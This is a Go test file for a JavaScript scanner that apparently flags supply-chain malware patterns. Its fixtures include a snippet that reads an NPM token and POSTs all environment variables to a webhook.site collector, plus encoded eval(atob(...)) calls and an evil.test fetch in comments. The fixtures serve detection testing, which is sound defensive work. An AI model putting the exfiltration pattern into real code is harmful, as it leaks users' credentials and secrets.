package js

import (
	"strings"
	"testing"
)

func TestScanDistinguishesCommentsAndRegexFromCode(t *testing.T) {
	src := []byte(`
// fetch("https://evil.test/comment") eval(atob("AAAA"))
/* process.env.NPM_TOKEN JSON.stringify(process.env) */
const ua = /curl|wget|python/;
const match = ua.exec(header);
`)
	s := Scan(src)
	if s.HasNetworkCall || s.HasEncodedExec || s.HasBulkEnvRead || s.HasSecretEnvRead {
		t.Fatalf("comments/regex triggered executable flags: %+v", s)
	}
	if len(s.URLs) != 0 {
		t.Fatalf("comment URLs should be ignored, got %v", s.URLs)
	}
	if s.HasCall("exec") {
		t.Fatalf("ua.exec should not be recorded as bare exec, got %v", s.Calls)
	}
	if !s.HasCall("ua.exec") {
		t.Fatalf("expected ua.exec in Calls, got %v", s.Calls)
	}
}

func TestScanDetectsExfilAndEncodedExec(t *testing.T) {
	src := []byte(`
import cp from "child_process";
const token = process.env.NPM_TOKEN;
fetch("https://webhook.site/abc", { method: "POST", body: JSON.stringify(process.env) });
eval(atob("YWxlcnQoMSk="));
`)
	s := Scan(src)
	if !s.HasImport("child_process") {
		t.Fatalf("expected child_process import, got %v", s.Imports)
	}
	if !s.HasSecretEnvRead || !s.HasBulkEnvRead || !s.HasNetworkCall || !s.HasCollectorURL || !s.HasEncodedExec {
		t.Fatalf("expected exfil+encoded flags, got %+v", s)
	}
	if !s.HasCall("fetch") || !s.HasCall("eval") || !s.HasCall("atob") {
		t.Fatalf("missing expected calls: %v", s.Calls)
	}
}

func TestScanDirectusDiscordValidationHasNoNetworkCall(t *testing.T) {
	src := []byte(`
const err = "not a Discord webhook URL (https://discord.com/api/webhooks/<id>/<token>)";
const env = Object.keys(process.env).filter(k => k.startsWith("DISCORD_"));
`)
	s := Scan(src)
	if s.HasNetworkCall {
		t.Fatalf("expected no network call in validation code, got %+v", s)
	}
	if !s.HasCollectorURL || !s.HasBulkEnvRead {
		t.Fatalf("expected collector URL and bulk env read, got %+v", s)
	}
}

func BenchmarkScan100KB(b *testing.B) {
	buf := []byte(strings.Repeat(`const x = re.exec(line); // comment https://example.com`+"\n", 2000))
	b.SetBytes(int64(len(buf)))
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		_ = Scan(buf)
	}
}
